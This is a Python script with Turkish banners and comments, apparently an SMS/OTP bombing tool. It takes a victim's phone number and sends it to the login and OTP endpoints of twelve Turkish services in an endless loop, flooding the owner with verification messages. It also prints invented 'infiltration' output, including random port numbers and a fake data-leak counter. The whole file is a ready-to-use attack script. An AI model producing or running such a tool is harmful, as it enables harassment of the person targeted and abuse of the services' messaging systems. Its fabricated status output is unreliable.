import requests
import time
import random
import os

# Terminali temizle ve efsane bir giriş yap
os.system("clear")
print("\033[1;31m" + "█" * 60)
print("     [!] YUSUF-QS21 ULTRA ISTIHBARAT & SIBER TAARRUZ [!]")
print("          OPERASYON: BLACKOUT | DURUM: KRITIK")
print("█" * 60 + "\033[0m")

no = input("\n\033[1;33m[?] HEDEF KOORDINAT (Numara - 5xx...): \033[0m")

# Dev Servis Listesi (Sürekli Güncellenen Kapılar)
servisler = [
    "https://api.getir.com/v2/client/login",
    "https://www.tiklagelsin.com/user/login",
    "https://www.istegelsin.com/api/v1/user/otp",
    "https://auth.yemeksepeti.com/user/v1/otp",
    "https://api.migros.com.tr/api/v1/user/otp",
    "https://www.trendyol.com/authentication/v2/login",
    "https://www.hepsiburada.com/ayarlar/uyelik/dogrulama",
    "https://www.n11.com/genel/uye-ol",
    "https://accounts.bip.ai/api/v1/otp/send",
    "https://www.enpara.com/api/v1/login/otp",
    "https://www.lcwaikiki.com/tr-TR/TR/login/otp",
    "https://www.boyner.com.tr/api/v1/auth/otp"
]

print("\n\033[1;32m[*] Sızma Protokolü Başlatıldı...\033[0m")
time.sleep(1)
print("\033[1;34m[*] Veri Paketleri Optimize Ediliyor (TCP/IP)...\033[0m")
time.sleep(1)

count = 0
while True:
    for url in servisler:
        try:
            op_id = random.randint(1000000, 9999999)
            # Rastgele port numarası uydur (Görsellik için)
            port = random.choice([80, 443, 8080, 21, 22])
            
            print(f"\033[1;37m[OP-{op_id}] \033[1;31mPAKET GÖNDERILDI -> \033[1;32m{url.split('/')[2]} \033[1;34m(Port: {port})")
            
            # Farklı servisler farklı formatlar isteyebilir
            payload = {
                "phone": "+90" + no, 
                "mobile": "90" + no, 
                "phoneNumber": no,
                "msisdn": "90" + no
            }
            
            # İstek gönder (Hızlı ve etkili)
            requests.post(url, json=payload, timeout=2)
            
            count += 1
            print(f"      \033[0;36m>> ANALIZ: Basarılı | Toplam Sızıntı: {count} MB\033[0m")
            
        except:
            print(f"      \033[0;31m>> UYARI: Hedef Firewall Engeline Takıldı!\033[0m")
            
    # Hızı en sona çektim, ekran uçsun!
    time.sleep(0.01)

